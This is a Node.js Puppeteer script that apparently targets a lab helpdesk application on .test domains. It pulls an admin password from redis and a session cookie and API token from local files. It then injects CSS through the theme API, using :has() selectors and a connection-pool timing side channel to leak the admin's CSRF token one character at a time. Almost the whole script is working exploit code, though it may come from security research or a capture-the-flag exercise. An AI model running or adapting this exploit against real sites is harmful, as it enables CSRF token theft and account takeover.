const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');

const HELPDESK = 'http://helpdesk.tessera.test:8080';
const FILES = 'http://files.tessera.test:8081';
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
const customerSid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];

function apiTheme(value) {
  return new Promise((resolve, reject) => {
    const req = http.request(HELPDESK + '/api/v1/theme', {
      method: 'PUT',
      headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json' },
    }, res => { res.resume(); res.on('end', resolve); });
    req.on('error', reject);
    req.end(JSON.stringify({ primary: value }));
  });
}

(async () => {
  const browser = await puppeteer.launch({ executablePath: '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-dev-shm-usage'] });
  const admin = await browser.newPage();
  await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin');
  await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  const csrf = await admin.$eval('meta[name=csrf-token]', e => e.content);
  console.log('Admin CSRF prefix:', csrf.slice(0, 4));
  await admin.setCookie({ name: 'tessera_sid', value: customerSid, domain: '.tessera.test', path: '/theme.css', url: FILES + '/' });

  const attacker = await browser.newPage();
  attacker.on('response', r => { if (r.url().includes('/api/live/poll')) console.log('ATTACKER RESPONSE', r.status(), r.url()); });
  attacker.on('requestfailed', r => { if (r.url().includes('/api/live/poll')) console.log('ATTACKER FAIL', r.url(), r.failure()); });
  await attacker.goto(FILES + '/');
  await attacker.evaluate(() => { window.probeWindow = window.open('about:blank', 'probe'); });
  const pages = await browser.pages();
  const target = pages[pages.length - 1];
  target.on('request', r => { if (r.url().includes('/api/live/poll')) console.log('TARGET REQUEST', r.url()); });
  target.on('response', async r => {
    if (r.url().endsWith('/theme.css')) console.log('THEME RESPONSE', (await r.text()).slice(0, 240));
  });
  target.on('console', m => console.log('TARGET CONSOLE', m.text()));

  async function run(guess) {
    await apiTheme(`red;&:has(input[name="_csrf"][value^="${guess}"]){background-image:url(/api/live/poll?timeout=4000)`);
    await attacker.evaluate(() => {
      window.blockers = [];
      for (let i = 0; i < 5; i++) window.blockers.push(fetch('http://helpdesk.tessera.test:8080/api/live/poll?timeout=6000', { mode: 'no-cors', credentials: 'include' }).catch(() => {}));
    });
    await new Promise(r => setTimeout(r, 300));
    const navigation = target.waitForNavigation({ waitUntil: 'domcontentloaded' }).catch(e => console.log('NAV', e.message));
    await attacker.evaluate(url => { window.probeWindow.location.href = url; }, HELPDESK + '/settings');
    await new Promise(r => setTimeout(r, 800));
    const elapsed = await attacker.evaluate(async () => {
      const start = performance.now();
      await fetch('http://helpdesk.tessera.test:8080/api/live/poll?timeout=0', { mode: 'no-cors', credentials: 'include' }).catch(() => {});
      return Math.round(performance.now() - start);
    });
    console.log('GUESS', guess, 'OBSERVER MS', elapsed);
    await navigation;
    console.log('CSSOM', await target.evaluate(() => [...document.styleSheets].filter(s => s.href?.endsWith('/theme.css')).flatMap(s => [...s.cssRules].map(r => r.cssText.slice(0, 500)))));
    await new Promise(r => setTimeout(r, 4500));
  }

  await run(csrf[0]);
  await run(csrf[0] === '0' ? '1' : '0');
  await browser.close();
})();
